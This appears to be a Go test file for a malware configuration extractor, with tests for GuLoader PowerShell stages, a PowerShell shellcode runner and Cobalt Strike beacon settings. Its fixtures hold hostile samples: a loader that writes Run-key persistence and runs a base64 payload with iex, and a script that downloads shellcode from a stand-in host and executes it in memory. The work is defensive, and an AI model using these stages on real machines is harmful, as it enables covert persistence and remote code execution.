package malconf

import (
	"encoding/binary"
	"strings"
	"testing"

	"github.com/debugactiveprocess/MaldocTrace/payload"
)

func only(t *testing.T, s Stage, extractor string) *Config {
	t.Helper()
	var got *Config
	for _, c := range Extract(s) {
		c := c
		if c.Extractor == extractor {
			got = &c
		}
	}
	return got
}

const guloaderStage = `Function Dec ([String]$a){$b='';For($i=1; $i -lt $a.Length-1; $i+=(1+1)){$b=$b+$a.Substring($i, 1)}$b}` +
	`$Conhost='System32\conhost.exe';$Ps32='SysWOW64\WindowsPowerShell\v1.0\powershell.exe';$Pre='%ZETA% -w 1 $v=(Get-ItemProperty -Path ';` +
	`$Key='HKCU:\SOFTWARE\AppDataLow\';$Post=').Lorem;%ZETA% ($v)';$File='Ipsum.Dal';$c=Join-Path $env:windir $Conhost;$p=Join-Path $env:windir $Ps32;` +
	`$Line=((gwmi win32_process -Filter ProcessId=$PID).CommandLine) -split '"';$Cmd=$Line[$Line.Count-2];` +
	`Set-ItemProperty -Path HKCU:\Environment -Name ZETA -Value $p -Force;` +
	`New-ItemProperty -Path HKCU:\SOFTWARE\AppDataLow -Name Lorem -Value $Cmd -PropertyType ExpandString -Force | Out-Null;` +
	`New-ItemProperty -Path HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run -Name Dolor -Value $Run -PropertyType ExpandString -Force | Out-Null;` +
	`if(([IntPtr]::Size -ne 4) -and (Test-Path $p)){& $c --headless $p -nop -w hidden -c $Cmd;exit;}else{$Path=Join-Path $env:AppData $File;` +
	`$Raw=[Convert]::FromBase64String(([IO.File]::ReadAllText($Path).Trim()));$Next=[Text.Encoding]::GetEncoding(28591).GetString($Raw,358909,$Raw.Length-358909);iex $Next;exit;}`

func TestGuLoaderPowerShellStage(t *testing.T) {
	c := only(t, Stage{Language: "PowerShell", Text: guloaderStage}, "guloader_powershell")
	if c == nil {
		t.Fatal("not recognised")
	}
	if c.Family != "GuLoader" || c.Confidence != High {
		t.Errorf("family %q confidence %q", c.Family, c.Confidence)
	}
	if c.InstallPath != `%APPDATA%\Ipsum.Dal` || c.Settings["script_offset"] != "358909" || c.Settings["environment_variable"] != "ZETA" {
		t.Errorf("config: %+v", c)
	}
	want := []string{`CurrentVersion\Run\Dolor`, `HKCU\SOFTWARE\AppDataLow\Lorem`, "ZETA"}
	for i, w := range want {
		if i >= len(c.Persistence) || !strings.Contains(c.Persistence[i], w) {
			t.Errorf("persistence %v, want %v", c.Persistence, want)
			break
		}
	}
	// The same read-and-run with none of the persistence is less specific.
	bare := `$Path=Join-Path $env:AppData $File;$File='a.bin';$Raw=[Convert]::FromBase64String([IO.File]::ReadAllText($Path));$n=[Text.Encoding]::ASCII.GetString($Raw,1000,$Raw.Length-1000);iex $n`
	if c := only(t, Stage{Language: "PowerShell", Text: bare}, "guloader_powershell"); c == nil || c.Confidence != Medium {
		t.Errorf("bare loader: %+v", c)
	}
	// An ordinary script is not a loader.
	if c := Extract(Stage{Language: "PowerShell", Text: `Get-ChildItem $env:AppData | Select-Object -First 5`}); len(c) != 0 {
		t.Errorf("ordinary script: %+v", c)
	}
	if c := only(t, Stage{Language: "VBScript", Text: guloaderStage}, "guloader_powershell"); c != nil {
		t.Error("matched a script of another language")
	}
}

func TestPowerShellShellcodeRunner(t *testing.T) {
	script := `Add-Type $Win32
[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}
$sc = (New-Object System.Net.WebClient).DownloadData("https://example.com:8443/font.woff")
[IntPtr]$addr = [Win32]::VirtualAlloc(0,$sc.Length,0x1000,0x40)
[System.Runtime.InteropServices.Marshal]::Copy($sc, 0, $addr, $sc.Length)
$h=[Win32]::CreateThread(0,0,$addr,0,0,0)`
	c := only(t, Stage{Language: "PowerShell", Text: script}, "powershell_shellcode_runner")
	if c == nil || c.Confidence != Low || len(c.Endpoints) != 1 {
		t.Fatalf("config: %+v", c)
	}
	e := c.Endpoints[0]
	if e.Role != "download" || e.Host != "example.com" || e.Port != 8443 || e.Protocol != "https" || e.URL != "https://example.com:8443/font.woff" {
		t.Errorf("endpoint: %+v", e)
	}
	if c.Settings["tls"] == "" || c.Settings["execution"] != "CreateThread" {
		t.Errorf("settings: %v", c.Settings)
	}
	// Code carried inside the script: nothing to configure.
	inline := `$sc=[Convert]::FromBase64String('AAAA');$a=[Win32]::VirtualAlloc(0,4,0x1000,0x40);[Win32]::CreateThread(0,0,$a,0,0,0)`
	if c := only(t, Stage{Language: "PowerShell", Text: inline}, "powershell_shellcode_runner"); c != nil {
		t.Errorf("inline shellcode: %+v", c)
	}
}

// beacon builds a settings table as a beacon stores it.
func beacon(key byte, settings ...[]byte) []byte {
	var b []byte
	for _, s := range settings {
		b = append(b, s...)
	}
	b = append(b, make([]byte, 64)...)
	for i := range b {
		b[i] ^= key
	}
	return append(append([]byte("MZ junk before the table "), b...), "trailer"...)
}

func short(id, v uint16) []byte {
	return binary.BigEndian.AppendUint16(binary.BigEndian.AppendUint16(binary.BigEndian.AppendUint16(binary.BigEndian.AppendUint16(nil, id), 1), 2), v)
}

func long(id uint16, v uint32) []byte {
	return binary.BigEndian.AppendUint32(binary.BigEndian.AppendUint16(binary.BigEndian.AppendUint16(binary.BigEndian.AppendUint16(nil, id), 2), 4), v)
}

func text(id uint16, size int, v string) []byte {
	b := binary.BigEndian.AppendUint16(binary.BigEndian.AppendUint16(binary.BigEndian.AppendUint16(nil, id), 3), uint16(size))
	return append(append(b, v...), make([]byte, size-len(v))...)
}

func TestCobaltStrikeBeacon(t *testing.T) {
	for _, key := range []byte{0x2E, 0x69, 0x00} {
		data := beacon(key,
			short(1, 8), short(2, 8443), long(3, 60000), long(4, 1048576), short(5, 20),
			text(7, 256, "\x30\x81\x9f\x30\x0d"), text(8, 256, "c2.example.com,/api/v1,cdn.example.org,/static"),
			text(9, 128, "Mozilla/5.0 (Windows NT 10.0)"), text(10, 64, "/submit"), text(30, 64, `%windir%\sysnative\rundll32.exe`),
			long(37, 305419896))
		c := only(t, Stage{Data: data}, "cobaltstrike_beacon")
		if c == nil {
			t.Fatalf("key %#x: not recognised", key)
		}
		if c.Family != "Cobalt Strike" || c.Confidence != High || c.UserAgent != "Mozilla/5.0 (Windows NT 10.0)" || c.CampaignID != "305419896" {
			t.Errorf("key %#x: %+v", key, c)
		}
		if len(c.Endpoints) != 2 || c.Endpoints[0].URL != "https://c2.example.com:8443/api/v1" || c.Endpoints[1].Host != "cdn.example.org" || c.Endpoints[1].Port != 8443 {
			t.Errorf("key %#x: endpoints %+v", key, c.Endpoints)
		}
		s := c.Settings
		if s["beacon_type"] != "HTTPS" || s["sleep_ms"] != "60000" || s["jitter_percent"] != "20" || s["http_post_uri"] != "/submit" ||
			s["spawn_to_x64"] != `%windir%\sysnative\rundll32.exe` {
			t.Errorf("key %#x: settings %v", key, s)
		}
		if c.Keys["public_key_der"] != "30819f300d" {
			t.Errorf("key %#x: keys %v", key, c.Keys)
		}
	}
	// The six starting bytes alone are not a beacon.
	if c := only(t, Stage{Data: append(make([]byte, 100), 0, 1, 0, 1, 0, 2, 0, 8, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9, 9)}, "cobaltstrike_beacon"); c != nil {
		t.Errorf("random bytes: %+v", c)
	}
}

func TestStagerFromProfile(t *testing.T) {
	// Nothing in plain data.
	if c := Extract(Stage{Data: []byte(strings.Repeat("plain text, not code. ", 20))}); len(c) != 0 {
		t.Errorf("text: %+v", c)
	}
	if payload.ProfileShellcode(nil) != nil && !payload.ProfileShellcode(nil).Empty() {
		t.Fatal("empty profile is not empty")
	}
}

func FuzzExtract(f *testing.F) {
	f.Add("PowerShell", guloaderStage, []byte{0x2E, 0x2F, 0x2E, 0x2F, 0x2E, 0x2C})
	f.Fuzz(func(t *testing.T, lang, text string, data []byte) {
		Extract(Stage{Language: lang, Text: text, Data: data})
	})
}
